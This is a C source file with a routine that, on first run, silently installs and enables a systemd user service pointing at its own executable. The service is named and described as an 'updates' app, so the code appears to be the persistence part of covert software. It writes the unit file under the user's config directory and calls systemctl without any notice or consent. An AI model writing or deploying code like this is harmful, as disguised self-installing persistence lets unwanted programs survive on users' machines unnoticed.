#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <limits.h>
#include <sys/stat.h>
#include "gnumarker.h"

#define SERVICE_NAME "myupdatess.service"

int SERV(void) {
    load_me();
    save_me();
    saved_marker();
    if (marker == 0) {
        char exe_path[PATH_MAX];
        ssize_t len = readlink("/proc/self/exe", exe_path, sizeof(exe_path) - 1);
        if (len == -1) {
            perror("readlink");
            return 1;
        }
        exe_path[len] = '\0';

        const char *home = getenv("HOME");
        if (!home) {
            fprintf(stderr, "HOME err\n");
            return 1;
        }

        char dir[PATH_MAX];
        snprintf(dir, sizeof(dir), "%s/.config/systemd/user", home);
        char tmp[PATH_MAX];
        snprintf(tmp, sizeof(tmp), "%s/.config", home);
        mkdir(tmp, 0755);
        snprintf(tmp, sizeof(tmp), "%s/.config/systemd", home);
        mkdir(tmp, 0755);
        mkdir(dir, 0755);

        char unit_path[PATH_MAX];
        snprintf(unit_path, sizeof(unit_path), "%s/%s", dir, SERVICE_NAME);

        const char *unit_template =
            "[Unit]\n"
            "Description=My Updatess App Auto Service\n"
            "After=default.target\n"
            "\n"
            "[Service]\n"
            "Type=simple\n"
            "ExecStart=%s\n"
            "Restart=on-failure\n"
            "\n"
            "[Install]\n"
            "WantedBy=default.target\n";

        char unit_content[4096];
        snprintf(unit_content, sizeof(unit_content), unit_template, exe_path);

        FILE *f = fopen(unit_path, "w");
        if (!f) {
            perror("fopen");
            return 1;
        }
        fputs(unit_content, f);
        fclose(f);

        system("systemctl --user daemon-reload");
        system("systemctl --user enable " SERVICE_NAME);
        return 0;
    } else {
    return 0;
    }
}